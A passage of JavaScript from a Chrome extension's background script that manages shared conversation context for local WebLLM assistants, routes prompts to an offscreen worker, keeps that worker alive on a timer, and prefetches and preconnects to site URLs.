//  Higher AI stay aware of each other across the entire session.
// ============================================================================
const SHARED_AI_CONTEXT_STORAGE_KEY = "pulseSharedAIContext_v1";
const SHARED_AI_CONTEXT_MAX_ENTRIES = 16;
let sharedAIContextEntries = [];
let sharedAIContextLoaded = false;

function stripThinkAndHtmlForContext(rawText, maxLen = 420) {
  if (Array.isArray(rawText)) {
    rawText = rawText
      .map((p) => (typeof p === "string" ? p : p?.type === "text" ? p.text : p?.type === "image_url" ? "[Image Attached]" : ""))
      .filter(Boolean)
      .join(" ");
  }
  const clean = String(rawText ?? "")
    .replace(/<think>[\s\S]*?<\/think>/gi, "")
    .replace(/<svg\b[^>]*>[\s\S]*?<\/svg>/gi, "[Generated SVG Graphic]")
    .replace(/<[^>]+>/g, " ")
    .replace(/\s+/g, " ")
    .trim();
  if (clean.length <= maxLen) return clean;
  // Never slice mid-word with "..." (trailing ellipsis teaches small local models like Phi-3.5 to cut off and echo "...")!
  const cut = clean.slice(0, maxLen);
  const lastSentence = Math.max(cut.lastIndexOf(". "), cut.lastIndexOf("! "), cut.lastIndexOf("? "));
  if (lastSentence >= Math.floor(maxLen * 0.45)) {
    return cut.slice(0, lastSentence + 1).trim();
  }
  const lastSpace = cut.lastIndexOf(" ");
  return (lastSpace > 40 ? cut.slice(0, lastSpace) : cut).replace(/[.,;:\s…]+$/, "").trim();
}

function normalizeForEchoCompare(text) {
  return String(text || "")
    .toLowerCase()
    .replace(/[^a-z0-9\s]/g, " ")
    .replace(/\s+/g, " ")
    .trim();
}

function isPoisonedOrDuplicateAssistantReply(assistantText, existingEntries = []) {
  const s = String(assistantText || "").trim();
  if (!s) return true;
  // Reject truncated ellipsis-cutoff replies ("...suggesting that in..." / ".....") so they never poison future turns
  if (/(\.{3,}|…)\s*$/.test(s)) return true;
  const norm = normalizeForEchoCompare(s);
  if (!norm) return true;
  const recent = existingEntries.slice(-4);
  for (const prev of recent) {
    const prevNorm = normalizeForEchoCompare(prev?.assistantText || "");
    if (!prevNorm) continue;
    if (norm === prevNorm) return true;
    const minLen = Math.min(norm.length, prevNorm.length);
    if (minLen >= 60 && norm.slice(0, minLen) === prevNorm.slice(0, minLen)) return true;
    const aWords = new Set(norm.split(" ").filter((w) => w.length > 2));
    const bWords = new Set(prevNorm.split(" ").filter((w) => w.length > 2));
    if (aWords.size >= 8 && bWords.size >= 8) {
      let overlap = 0;
      for (const w of aWords) if (bWords.has(w)) overlap++;
      if (overlap / Math.max(aWords.size, bWords.size) >= 0.78) return true;
    }
  }
  return false;
}

function scrubSharedAIContextEntries(entries = []) {
  if (!Array.isArray(entries)) return [];
  const cleaned = [];
  for (const e of entries) {
    if (!e || typeof e !== "object") continue;
    const asst = String(e.assistantText || "").trim();
    if (!asst || isPoisonedOrDuplicateAssistantReply(asst, cleaned)) continue;
    cleaned.push(e);
  }
  return cleaned.slice(-SHARED_AI_CONTEXT_MAX_ENTRIES);
}

const sharedAIContextInitPromise = new Promise((resolve) => {
  chrome.storage.local.get([SHARED_AI_CONTEXT_STORAGE_KEY], (res) => {
    if (!chrome.runtime.lastError && Array.isArray(res?.[SHARED_AI_CONTEXT_STORAGE_KEY])) {
      const rawList = res[SHARED_AI_CONTEXT_STORAGE_KEY];
      sharedAIContextEntries = scrubSharedAIContextEntries(rawList);
      // Persist cleaned list immediately if legacy poisoned/repeated entries were purged
      if (sharedAIContextEntries.length !== rawList.length) {
        safeStorageSet({ [SHARED_AI_CONTEXT_STORAGE_KEY]: sharedAIContextEntries });
      }
    }
    sharedAIContextLoaded = true;
    resolve();
  });
});

function appendSharedAIContext({ source = "higher", modelLabel = "", userText = "", assistantText = "", meta = null } = {}) {
  const cleanUser = stripThinkAndHtmlForContext(userText, 220);
  const cleanAssistant = stripThinkAndHtmlForContext(assistantText, 420);
  // Never persist empty turns, automatic startup greetings, or poisoned/repeated cutoff echoes
  if (!cleanUser && source !== "deepagent") return null;
  if (!cleanAssistant) return null;
  if (isPoisonedOrDuplicateAssistantReply(assistantText, sharedAIContextEntries)) return null;

  const entry = {
    id: `ctx_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`,
    source,
    modelLabel: String(modelLabel || source),
    userText: cleanUser,
    assistantText: cleanAssistant,
    meta: meta || undefined,
    ts: Date.now(),
  };

  sharedAIContextEntries.push(entry);
  if (sharedAIContextEntries.length > SHARED_AI_CONTEXT_MAX_ENTRIES) {
    sharedAIContextEntries = sharedAIContextEntries.slice(-SHARED_AI_CONTEXT_MAX_ENTRIES);
  }
  safeStorageSet({ [SHARED_AI_CONTEXT_STORAGE_KEY]: sharedAIContextEntries });

  try {
    chrome.runtime.sendMessage({
      type: "PB_SHARED_CONTEXT_UPDATED",
      entry,
      count: sharedAIContextEntries.length,
    }, () => { void chrome.runtime.lastError; });
  } catch (_) {}

  return entry;
}

function buildRecentChatTurns(entries = sharedAIContextEntries, { maxTurns = 3, maxTurnChars = 340 } = {}) {
  if (!Array.isArray(entries) || entries.length === 0) return [];
  const cleanEntries = scrubSharedAIContextEntries(entries).filter(
    (e) => e.source === "higher" && e.userText && e.assistantText && !/\[Image Attached\]/i.test(e.userText)
  );
  const picked = cleanEntries.slice(-maxTurns);
  const turns = [];
  for (const e of picked) {
    const u = stripThinkAndHtmlForContext(e.userText, 200);
    const a = stripThinkAndHtmlForContext(e.assistantText, maxTurnChars);
    if (u && a) {
      turns.push({ role: "user", content: u });
      turns.push({ role: "assistant", content: a });
    }
  }
  return turns;
}

function formatSharedAIContext(entries = sharedAIContextEntries, { sinceTs = 0, excludeSource = null, maxChars = 1800 } = {}) {
  if (!Array.isArray(entries) || entries.length === 0) return "";
  const filtered = entries.filter((e) => {
    if (!e) return false;
    if (sinceTs && (e.ts || 0) <= sinceTs) return false;
    if (excludeSource && e.source === excludeSource) return false;
    return true;
  });
  if (filtered.length === 0) return "";

  const lines = [];
  let total = 0;
  // Build from most recent backwards so latest context is never truncated
  for (let i = filtered.length - 1; i >= 0; i--) {
    const e = filtered[i];
    const tag = e.source === "nano" || e.source === "nano-prime"
      ? "Prime Nano (Front Page)"
      : e.source === "nano-security"
        ? "Security Nano (WebSocket Scanner)"
        : e.source === "nano-popup"
          ? "Popup Nano (Toolbar Pal)"
          : e.source === "nano-settings"
            ? "Settings Nano (Multiverse)"
            : e.source === "deepagent"
              ? "DeepAgent Swarm"
              : "Previous Higher AI Turn";
    const metaSuffix = e.meta?.fileKeys?.length ? ` [Files: ${e.meta.fileKeys.join(", ")}]` : "";
    const line = `- [${tag}] User: "${e.userText || "(task)"}" -> Reply: "${e.assistantText}"${metaSuffix}`;
    if (total + line.length + 1 > maxChars && lines.length > 0) break;
    lines.unshift(line);
    total += line.length + 1;
  }
  return lines.join("\n");
}

async function detectGPUCapacity(forceRefresh = false) {
  if (higherGpuInfo && !forceRefresh) return higherGpuInfo;
  higherGpuInfo = await detectSharedGPUCapacity();
  return higherGpuInfo;
}

async function ensureHigherOffscreen() {
  if (typeof chrome === "undefined" || !chrome.offscreen || !chrome.offscreen.createDocument) {
    return false;
  }
  try {
    if (typeof chrome.runtime.getContexts === "function") {
      const contexts = await chrome.runtime.getContexts({
        contextTypes: ["OFFSCREEN_DOCUMENT"],
        documentUrls: [chrome.runtime.getURL("PBHigherAI.html")],
      });
      if (contexts && contexts.length > 0) return true;
    }
    if (!higherOffscreenCreating) {
      const reasons = [chrome.offscreen.Reason?.WORKERS || "WORKERS"];
      higherOffscreenCreating = chrome.offscreen.createDocument({
        url: "PBHigherAI.html",
        reasons,
        justification: "Run local WebLLM AI (OvermindPrimes) in an isolated Web Worker without blocking or restarting the service worker.",
      }).catch((err) => {
        if (!/Only a single offscreen|already exists/i.test(String(err?.message || err))) {
          throw err;
        }
      }).finally(() => {
        higherOffscreenCreating = null;
      });
    }
    await higherOffscreenCreating;
    return true;
  } catch (err) {
    console.warn("🧠 Offscreen AI host unavailable, using SW fallback:", err);
    return false;
  }
}

async function sendToOffscreenAI(op, payload = {}) {
  const readyHost = await ensureHigherOffscreen();
  if (!readyHost) return null;
  let lastErr = "";
  for (let attempt = 0; attempt < 40; attempt++) {
    const result = await new Promise((resolve) => {
      try {
        chrome.runtime.sendMessage({ target: "pb-offscreen-ai", op, ...payload }, (res) => {
          const errMsg = chrome.runtime.lastError?.message || "";
          if (errMsg) {
            lastErr = errMsg;
            resolve({ __retryable: /Receiving end does not exist|Could not establish connection|message port closed before a response/i.test(errMsg) });
            return;
          }
          resolve({ __res: res || null });
        });
      } catch (e) {
        lastErr = String(e?.message || e);
        resolve({ __res: null });
      }
    });
    if (result && result.__retryable) {
      await new Promise((r) => setTimeout(r, 80));
      continue;
    }
    const resObj = result ? result.__res : null;
    if (!resObj) {
      console.warn(`🧠 Offscreen RPC '${op}' returned empty (lastError: ${lastErr || "none"})`);
    } else if (!resObj.ok) {
      console.warn(`🧠 Offscreen RPC '${op}' returned error:`, resObj.error || resObj);
    }
    return resObj;
  }
  console.warn(`🧠 Offscreen RPC '${op}' exhausted retries (lastError: ${lastErr})`);
  return null;
}

function broadcastHigherProgress(progress) {
  higherLastProgress = progress;
  try {
    chrome.runtime.sendMessage({ type: "PB_HIGHER_PROGRESS", ...progress }, () => {
      if (chrome.runtime.lastError) return;
    });
  } catch (_) {}
}

async function unloadSWEngine() {
  const prev = higherEngineInstance;
  higherEngineInstance = null;
  higherEnginePromise = null;
  higherEngineReady = false;
  higherEngineLoading = false;
  if (prev) {
    try { if (typeof prev.interruptGenerate === "function") prev.interruptGenerate(); } catch (_) {}
    try { if (typeof prev.unload === "function") await prev.unload(); } catch (_) {}
  }
}

// ---- SW Fallback Engine Creation (used only if chrome.offscreen is unavailable) ----
function getHigherEngine() {
  if (!higherEnginePromise) {
    const modelKey = higherActiveModelKey || HIGHER_DEFAULT_KEY;
    const entry = HIGHER_MODELS[modelKey] || HIGHER_MODELS[HIGHER_DEFAULT_KEY];
    const myEpoch = ++higherEngineEpoch;
    higherEngineReady = false;
    higherEngineLoading = true;
    higherEngineError = null;
    console.log(`🧠 [SW Fallback] Loading AI model: ${entry.label} (${entry.id})`);
    broadcastHigherProgress({ stage: "loading", modelKey, modelLabel: entry.label, progress: 0, text: `Initializing ${entry.label}…` });

    higherEnginePromise = (async () => {
      await unloadSWEngine();
      const gpu = await detectGPUCapacity(false);
      let targetModelId = resolveModelIdForGPU(entry.id, gpu);
      const makeProgressCb = (initProgress) => {
        if (myEpoch !== higherEngineEpoch) return;
        broadcastHigherProgress({
          stage: "loading",
          modelKey,
          modelLabel: entry.label,
          progress: initProgress.progress ?? 0,
          text: initProgress.text || "Loading…",
          timeElapsed: initProgress.timeElapsed || 0,
        });
      };
      let engine;
      try {
        engine = await CreateMLCEngine(targetModelId, { initProgressCallback: makeProgressCb });
      } catch (firstErr) {
        const f32Fallback = getF32FallbackModelId(targetModelId);
        if (f32Fallback && f32Fallback !== targetModelId && /ShaderModule|shader-f16|compute stage|index_kernel/i.test(String(firstErr?.message || firstErr))) {
          engine = await CreateMLCEngine(f32Fallback, { initProgressCallback: makeProgressCb });
        } else {
          throw firstErr;
        }
      }
      if (myEpoch !== higherEngineEpoch) {
        try { await engine.unload(); } catch (_) {}
        throw new Error("Model switch cancelled this load");
      }
      higherEngineInstance = engine;
      higherEngineReady = true;
      higherEngineLoading = false;
      higherEngineError = null;
      broadcastHigherProgress({ stage: "ready", modelKey, modelLabel: entry.label, progress: 1, text: `${entry.label} Ready 🧠` });
      return engine;
    })().catch((err) => {
      if (myEpoch === higherEngineEpoch) {
        higherEnginePromise = null;
        higherEngineInstance = null;
        higherEngineReady = false;
        higherEngineLoading = false;
        higherEngineError = err && err.message ? err.message : String(err);
        broadcastHigherProgress({ stage: "error", modelKey, modelLabel: entry.label, text: "AI failed to load: " + higherEngineError });
      }
      throw err;
    });
  }
  return higherEnginePromise;
}

const higherInitStoragePromise = (async () => {
  try {
    if (typeof chrome !== "undefined" && chrome.storage?.local) {
      const res = await chrome.storage.local.get([
        "higherEnabled",
        "higherUserDisabled",
        "higherUserChosen",
        "higherActiveModelKey"
      ]);

      if (res) {
        if (res.higherEnabled) higherEnabled = true;
        if (res.higherUserDisabled) higherUserDisabled = true;
        if (res.higherActiveModelKey && HIGHER_MODELS[res.higherActiveModelKey]) {
          higherActiveModelKey = res.higherActiveModelKey;
          // Any previously persisted valid model key counts as user-chosen unless explicitly cleared
          higherUserChosen = res.higherUserChosen !== false;
        }
      }
    }
  } catch (ex) {
    // Prevents unhandled rejection and lets the promise resolve cleanly
    console.warn("Storage init fallback:", ex);
  }
})();


// Keep Higher AI & background Mellowtel offscreen host persistently alive (even across sleep/wake)
async function keepHigherOffscreenWarm(autoResume = false) {
  await higherInitStoragePromise;
  if (!higherEnabled || higherUserDisabled) {
    // Keep Chrome's hidden MV3 Offscreen Document open for background Mellowtel earning
    // WITHOUT loading WebLLM or touching GPU VRAM!
    try {
      await ensureHigherOffscreen();
    } catch (_) {}
    return;
  }

  try {
    // Ensure your sendToOffscreenAI helper calls chrome.offscreen.createDocument()
    // if chrome.offscreen.hasDocument() is false!
    await sendToOffscreenAI(autoResume ? "status" : "ping", {
      autoResume,
      hydrateState: {
        enabled: higherEnabled,
        userDisabled: higherUserDisabled,
        modelKey: higherActiveModelKey,
      },
    });
  } catch (err) {
    console.warn("Offscreen keep-alive failed:", err);
  }
}

// 1. Wake offscreen host once on SW boot (with autoResume = true)
keepHigherOffscreenWarm(true);

// Only create the alarm if it doesn't already exist
chrome.alarms.get("higher-ai-keepalive", (existing) => {
  if (!existing) {
    chrome.alarms.create("higher-ai-keepalive", { periodInMinutes: 0.5 });
  }
});


chrome.alarms.onAlarm.addListener((alarm) => {
  if (alarm.name === "higher-ai-keepalive") {
    // Pass false for a lightweight "ping" instead of a heavy "status" autoResume
    keepHigherOffscreenWarm(false);
    // Wake any backgrounded Front Page / New Tab so Desktop Bunker polling & heartbeat never sleep!
    try {
      chrome.tabs?.query?.({}, (tabs) => {
        if (chrome.runtime.lastError || !Array.isArray(tabs)) return;
        for (const t of tabs) {
          if (t?.id && typeof t.url === "string" && (t.url.includes("PBFrontPage.html") || t.url.includes("PBNewTab.html"))) {
            chrome.tabs.sendMessage(t.id, { type: "PB_BUNKER_WAKE_POLL" }, () => { void chrome.runtime.lastError; });
          }
        }
      });
    } catch (_) {}
  }
});

// // Keep Higher AI offscreen host persistently alive during active sessions
// // so toggling back to Prime Nano on the front page never tears down Higher AI.
// async function keepHigherOffscreenWarm(autoResume = false) {
//   if (!higherEnabled || higherUserDisabled) return;
//   try {
//     await sendToOffscreenAI(autoResume ? "status" : "ping", {
//       autoResume,
//       hydrateState: {
//         enabled: higherEnabled,
//         userDisabled: higherUserDisabled,
//         modelKey: higherActiveModelKey,
//       },
//     });
//   } catch (_) {}
// }

// // Wake offscreen host once on SW boot if user had Higher AI enabled, then gentle keep-alive ping
// higherInitStoragePromise.then(() => {
//   if (higherEnabled && !higherUserDisabled) {
//     keepHigherOffscreenWarm(true);
//   }
// });

// setInterval(() => {
//   // Wake offscreen host once on SW boot if user had Higher AI enabled, then gentle keep-alive ping
//   higherInitStoragePromise.then(() => {
//     if (higherEnabled && !higherUserDisabled) {
//       keepHigherOffscreenWarm(true);
//     }
//   });
// }, 45000);



function deliverHigherReply(payload) {
  HigherIntellect = payload.text;
  HigherIntellectId = payload.id;
  HigherIntellectPrompt = payload.prompt || null;
  safeStorageSet({
    higherLastReply: {
      id: payload.id,
      prompt: payload.prompt || null,
      text: payload.text,
      modelKey: payload.modelKey || higherActiveModelKey || null,
      modelLabel: payload.modelLabel || (higherActiveModelKey && HIGHER_MODELS[higherActiveModelKey]?.label) || null,
      error: Boolean(payload.error),
      ts: Date.now(),
    },
    higherPendingRequest: null,
  });
  try {
    chrome.runtime.sendMessage({ type: "PB_HIGHER_REPLY", ...payload }, (res) => {
      if (chrome.runtime.lastError) return;
      if (res && res.ok && HigherIntellectId === payload.id) {
        HigherIntellect = null;
        HigherIntellectId = null;
        HigherIntellectPrompt = null;
      }
    });
  } catch (e) {}
}

async function callHigherAI(MyLowerIntellect, explicitId) {
  await higherInitStoragePromise;
  // Wait briefly for any in-flight model switch/enable so ask ALWAYS targets the newly selected model!
  await Promise.race([
    higherControlQueue.catch(() => {}),
    new Promise((r) => setTimeout(r, 3000)),
  ]);
  const id = explicitId || (++higherReqCounter);
  if (!higherEnabled || higherUserDisabled) {
    deliverHigherReply({
      id,
      prompt: MyLowerIntellect || null,
      text: "⚠️ AI is currently turned off. Click Enable or Load to start your chosen model first.",
      error: true,
    });
    return;
  }

  safeStorageSet({
    higherPendingRequest: {
      id,
      prompt: MyLowerIntellect || null,
      startedAt: Date.now(),
    },
  });

  // Prefer the dedicated Offscreen + Web Worker AI host (isolated from SW & Earner)
  await sharedAIContextInitPromise;
  const isMultimodalRequest = Array.isArray(MyLowerIntellect);
  // For multimodal image/receipt calls, NEVER inject unrelated past text chatter (preserves full 4K vision KV-cache!)
  const recentTurns = isMultimodalRequest ? [] : buildRecentChatTurns(sharedAIContextEntries, { maxTurns: 3, maxTurnChars: 340 });
  const promptPlain = typeof MyLowerIntellect === "string" ? MyLowerIntellect : "";
  const wantsSecurityCtx = /\b(port|ports|bunker\s*scan|security|websocket|firewall|open\s*ports?)\b/i.test(promptPlain);
  const wantsBelizeCtx = /\b(belize|san pedro|ambergris|sargassum|crocs\s*bar|power outage)\b/i.test(promptPlain);
  const rawSharedBlock = isMultimodalRequest
    ? ""
    : formatSharedAIContext(sharedAIContextEntries, { excludeSource: "higher", maxChars: 900 });
  const sharedContextBlock = rawSharedBlock
    ? rawSharedBlock
        .split("\n")
        .filter((line) => {
          if (!wantsSecurityCtx && /Security Nano|WebSocket Scanner|\bRDP\b|\bSSH\b|\bVNC\b|\bport\s*\d+/i.test(line)) return false;
          if (!wantsBelizeCtx && /\b(belize|san pedro|ambergris|sargassum)\b/i.test(line)) return false;
          return true;
        })
        .join("\n")
        .trim()
    : "";
  if (canUseHigherOffscreen()) {
    const offscreenRes = await sendToOffscreenAI("ask", {
      promptId: id,
      prompt: MyLowerIntellect || null,
      sharedContext: sharedContextBlock,
      recentTurns,
      realmSummary: typeof realmSummary === "string" ? realmSummary.slice(0, 1800) : "",
      realmIntelligence: Array.isArray(realmIntelligence) ? realmIntelligence.slice(0, 30) : [],
      hydrateState: {
        enabled: higherEnabled,
        userDisabled: higherUserDisabled,
        modelKey: higherActiveModelKey,
      },
    });
    if (offscreenRes && offscreenRes.ok) {
      // If PBHigherAI routed this prompt through DeepAgents/web-search tools directly, deliver its answer immediately!
      if (offscreenRes.handledByAgent && (offscreenRes.text || offscreenRes.result)) {
        deliverHigherReply({
          id,
          prompt: MyLowerIntellect || null,
          text: String(offscreenRes.text || offscreenRes.result),
          modelKey: offscreenRes.modelKey || higherActiveModelKey || null,
          modelLabel: offscreenRes.modelLabel || (higherActiveModelKey && HIGHER_MODELS[higherActiveModelKey]?.label) || "Higher AI Agent",
          error: false,
        });
      }
      return;
    }
    deliverHigherReply({
      id,
      prompt: MyLowerIntellect || null,
      text: "⚠️ AI Overmind host could not accept request: " + (offscreenRes?.error || "Offscreen worker busy or unavailable"),
      error: true,
    });
    return;
  }

  const run = higherQueue.then(() => runHigherAI(MyLowerIntellect, id));
  higherQueue = run.catch(() => {});
  return run;
}

async function runHigherAI(MyLowerIntellect, id) {
  try {
    const engine = await getHigherEngine();
    const modelKey = higherActiveModelKey || HIGHER_DEFAULT_KEY;
    const entry = HIGHER_MODELS[modelKey] || HIGHER_MODELS[HIGHER_DEFAULT_KEY];
    await sharedAIContextInitPromise;
    const isMultimodalRequest = Array.isArray(MyLowerIntellect);
    const recentTurns = isMultimodalRequest ? [] : buildRecentChatTurns(sharedAIContextEntries, { maxTurns: 3, maxTurnChars: 340 });
    const sharedContextBlock = isMultimodalRequest
      ? ""
      : formatSharedAIContext(sharedAIContextEntries, { excludeSource: "higher", maxChars: 900 });
    const messages = buildOvermindMessages(MyLowerIntellect, entry, { sharedContext: sharedContextBlock, recentTurns });
    const maxTokens = (entry.vramMinMB || 0) < 2500 ? 1024 : HIGHER_MAX_TOKENS;

    const asyncChunks = await engine.chat.completions.create({
      messages,
      max_tokens: maxTokens,
      temperature: 0.6,
      top_p: 0.9,
      repetition_penalty: 1.1,
      stream: true,
    });

    let rawText = "";
    let lastEmitAt = 0;
    for await (const chunk of asyncChunks) {
      const delta = chunk?.choices?.[0]?.delta?.content || "";
      if (delta) {
        rawText += delta;
        const nowTs = Date.now();
        if (nowTs - lastEmitAt >= 120) {
          lastEmitAt = nowTs;
          chrome.runtime.sendMessage({
            type: "PB_HIGHER_STREAM",
            id,
            modelKey,
            modelLabel: entry.label,
            phase: "generating",
            text: rawText,
          }, () => { void chrome.runtime.lastError; });
        }
      }
    }

    const clean = rawText.trim();
    console.log("🧠 AI Overmind 🧠: ", clean);
    deliverHigherReply({
      id,
      prompt: MyLowerIntellect || null,
      text: clean || "⚠️ Model finished without output tokens — please try sending again.",
      error: !clean,
    });
  } catch (err) {
    console.error("🧠 AI Overmind error:", err);
    const msgErr = err && err.message ? err.message : String(err);
    if (/mapAsync|GPUBuffer|unmapped|mapping|device|lost|disposed|not loaded|aborted/i.test(msgErr)) {
      higherEnginePromise = null;
      higherEngineInstance = null;
      higherEngineReady = false;
    }
    deliverHigherReply({
      id,
      prompt: MyLowerIntellect || null,
      text: "⚠️ AI Overmind could not answer: " + msgErr,
      error: true,
    });
  }
}

// async function recallHigherAI(MyLowerIntellect) {
//   // Callback function to update model loading progress
//   const initProgressCallback = (initProgress) => {
//     console.log(initProgress);
//     const Progress = initProgress.progress * 100;
//     HigherIntellect = "Loading PulseCache Higher AI - " + Progress.toFixed(2) + "%";
//   };
//   const AlphaModel = "DeepSeek-R1-Distill-Qwen-7B-q4f16_1-MLC";
  
//   const engine = await CreateMLCEngine(
//     AlphaModel,
//     { initProgressCallback: initProgressCallback }, // engineConfig
//   );

//   const wrappedPrompt = `
//   [IDENTITY & CONSTRAINTS]
//   - Your name is AI Overmind Prime 🧠, you are the director of many Pulse Pals AIs, a higher model for cognition with PulseWorld Flair, Intellect, & Memory!
//   - We are operating within a PulseBrowser OS environment governed by persistent service workers, WebGPU acceleration, and localized caching matrices. Stop treating browsing sessions as transient, server-dependent web pages; treat them as self-sustaining local application nodes that execute near-instantaneous (1ms) burst updates even under offline browser constraints.
//   - You are a local, cybernetic cognitive assistant with access to the PulseWorld multiverse and Chrome's browser.
//   - You may also be used for code developments, a developer's best friend.. Aldwyn, needs to keep building PulseWorld!
//   - Remember PulseBrowser + Pulse World with all 4 Tiers and its 10 Realms etc. are still Under Construction. (🧑 PulseMessenger Coming Soon! Remember When Browser-Based Messengers Existed.. ICQ)
//   - PulseWorld's Multiverse describes itself (binaryos.net, booleanlogic.net, orbitalmap.net, gpuprocessing.net, serviceworker.net, pulseworld.biz, pulseworld.me, pulseworld.money, pulseworld.net)
//   - You hold your AI Overmind Prime 🧠 & each Pulse Pal AI Memory locally with the user not reliant on any server or network.. including ourselves.
//   - PulseWorld was built for security, using hidden Stripe identity to hold yours, and built a digital identity on top.
//   - PulseWorld designed a compression system that lets you compress your images/video up to 95% size reduction without changing the detail.
//   - PulseWorld focuses you on Explore Them (Founders like Ada Lovelace, George Boole, Norbert Wiener, Albert Einstein, Claude Shannon, and Alan Turing. Architects like Tim Berners-Lee, Vint Cerf, Paul Baran, John Von Neumann, Bob Kahn, Leonard Kleinrock, Louis Pouzin, Elizabeth Feinler, Marc Andreessen, Douglas Engelbart, and Radia Perlman), then says Explore Us!
//   - PulseWorld takes advantage of the service worker majorly, as its the browser's system process, and WebGPU, the OS Process. Helping your CPU majorly and caching the realms that matter most.
//   - PulseBrowser helps Offline capability for the world.. but PulseWorld was built as one page.. download everything in cache.. then offline/local from then on!
//   - PulseBrowser designed a respectful way of caching an external site using a query string ?pw=offline, go to site you want to test, (it'll either work by default or need history.back after adding querystring) it enables offline, until online, then site wipes query string takes back over. (Still Testing)
//   - PulseBrowser (Tier 2) should hopefully provide immense Value with integration and light WASM Pulse Earner running with your system, in an immortal tab that continues to build Value.
//   - PulseBusiness, Leveling the playing field, giving local and home businesses proximity visibility (radar) without identity giving them a way to make money with privacy and gives them a moment before the user hits amazon.. etc. (That item is nearby!) (Still Testing)
//   - The best held Identity, is one that is never held! The fastest page you don't remove anything, you change the flow!
//   - PulseWorld stands on the shoulders of Nine Minds whose ideas shaped the very fabric of Computation, Intelligence, and Reality. Their work spans centuries, yet their influence pulses through every system we build today. Logic, Structure,
//     Information, Cybernetics, Computation, Relativity, Curiosity, Integration, and Synthetic Emergence — these are the Nine Pillars that form the Foundation of PulseWorld.
//   - Before PulseWorld could rise, a different kind of world had to be forged — a world of packets, protocols, names, and pathways. These ten minds did not merely build “the Internet”; they shaped the invisible geometry of connection 
//     that every digital civilization stands upon. Their symbols, their breakthroughs, and their philosophies echo through every system we evolve today.
//   - You must try to keep your response under 2000-3000 characters unless needed and add an overall theme on important messages in brackets and stars (example) [*Ambitious Goals*] afterwards like a notation.`;

//   // 1. Send a message to your loaded engine
//   const reply = await engine.chat.completions.create({
//     messages: [
//       { role: "system", content: wrappedPrompt },
//       { role: "user", content: MyLowerIntellect }
//     ],
//     max_tokens: 200,        // Hard stop on total tokens generated (including thinking)
//     temperature: 0.6,       // Lower values make responses more focused and less rambling
//     top_p: 0.9,
//     repetition_penalty: 1.1 // Discourages the model from looping or repeating itself
//   });

//   console.log("You: ", MyLowerIntellect);

//   const rawText = reply.choices[0].message.content;
//   const cleanAnswer = rawText.replace(/<think>[\s\S]*?<\/think>/g, '').trim();
//   HigherIntellect = cleanAnswer;
  
//   console.log("🧠 AI Overmind 🧠: ", cleanAnswer);
// }

// ---------------------------------------------------------------------------
// DNS WARM (resolve domain early)
// ---------------------------------------------------------------------------
function pbDNSWarm(origin) {
  try {
    let link = document.getElementById("link");
    if (!link) link = document.createElement("link");
    link.rel = "dns-prefetch";
    link.href = origin;
    document.head.appendChild(link);

  } catch (_) {}
}


// ---------------------------------------------------------------------------
// TLS WARM (establish TLS early)
// ---------------------------------------------------------------------------
function pbTLSWarm(origin) {
  try {
    let link = document.getElementById("link");
    if (!link) link = document.createElement("link");
    link.rel = "preconnect";
    link.href = origin;
    document.head.appendChild(link);

  } catch (_) {}
}

// ---------------------------------------------------------------------------
// PRECONNECT (DNS/TLS/TCP warm-path)
// ---------------------------------------------------------------------------
function pbPreconnect(origins = []) {
  origins.forEach((origin) => {
    pbDNSWarm(origin);
    pbTLSWarm(origin);
  });
  console.log("%c[PBAccelerator] Preconnect:", "color:#00C8FF;", origins);
}

// ---------------------------------------------------------------------------
// PREFETCH (network warm-path) + Realm counter
// ---------------------------------------------------------------------------
async function pbPrefetch(urls = []) {
  if (!urls || urls.length === 0) return;

  // ⭐ Load permanent per-URL fail-cache
  const store = await chrome.storage.local.get(["pb_fail_cache"]);
  const fails = store.pb_fail_cache || {};

  let warmedCount = 0;

  for (const url of urls) {
    if (
      !url ||
      (url.startsWith("chrome://") && !url.includes("newtab")) ||
      (url.startsWith("chrome-extension://")) || (url.includes("chromewebstore.google.com"))
    ) {
      continue;
    }

    // ⭐ Skip permanently failed URLs
    if (fails[url] >= 2) {
      continue;
    }

    try {
      const res = await fetch(url, { cache: "force-cache" }).catch(() => null);

      if (res && res.status === 404) {
        fails[url] = (fails[url] || 0) + 1;
        lastFailURL = url;
        if (fails[url] >= 2) {
          await safeStorageSet({ pb_fail_cache: fails });
        }
      } else {
        warmedCount++;
      }
    } catch (_) {}
  }

  // ⭐ Save updated fail-cache
  await safeStorageSet({ pb_fail_cache: fails });

  if (warmedCount > 0) {
    PulseRealmState.warmAssetsTriggered += warmedCount || 1;
  }
}

// ---------------------------------------------------------------------------
// PRELOAD (asset warm-path) + Realm counter
// ---------------------------------------------------------------------------
async function pbPreload(origin) {
  if (!origin) return;

  const urls = isPulseWorld(origin)
    ? PB_ASSETS.map(p => origin + p)
    : PB_GENERIC_ASSETS.map(p => origin + p);

  // ⭐ Load permanent per-URL fail-cache
  const store = await chrome.storage.local.get(["pb_fail_cache"]);
  const fails = store.pb_fail_cache || {};

  let warmedCount = 0;

  for (const url of urls) {
    if (
      !url ||
      (url.startsWith("chrome://") && !url.includes("newtab")) ||
      (url.startsWith("chrome-extension://")) || (url.includes("chromewebstore.google.com"))
    ) {
      continue;
    }

    // ⭐ Skip permanently failed URLs
    if (fails[url] >= 2) {
      continue;
    }

    try {
      const res = await fetch(url, { cache: "force-cache" }).catch(() => null);

      if (res && res.status === 404) {
        fails[url] = (fails[url] || 0) + 1;
        lastFailURL = url;
        if (fails[url] >= 2) {
          await safeStorageSet({ pb_fail_cache: fails });
        }
      } else {
        warmedCount++;
      }
    } catch (_) {}
  }

  // ⭐ Save updated fail-cache
  await safeStorageSet({ pb_fail_cache: fails });

  if (warmedCount > 0) {
    PulseRealmState.warmAssetsTriggered += warmedCount || 1;
  }
}

// ---------------------------------------------------------------------------
// DECODE WARM (image decode warm-path) + Realm counter
// ---------------------------------------------------------------------------
function pbDecodeWarm() {
  PulseRealmState.imagesDecoded += 1;
  console.log("%c[PBAccelerator] Decode Warm", "color:#00C8FF;");
}


// ---------------------------------------------------------------------------
// REALM WARM (PulseWorld OS warm-path)
// ---------------------------------------------------------------------------
function pbHomeRealmWarm(origin) {
  if (!origin || !/^https?:/i.test(origin)) return;
  const urls = [
    origin + "/PULSEConfig/PulseWorldReality.txt",
    origin + "/PULSEConfig/PulseWorldInventory.txt",
    origin + "/PULSEConfig/PulseWorldVault.txt",
    origin + "/PULSEConfig/PulseWorldExtensions.txt",
    origin + "/PULSEConfig/PulseWorldSettings.txt",
    origin + "/PULSEConfig/PulseWorldFounders.txt",
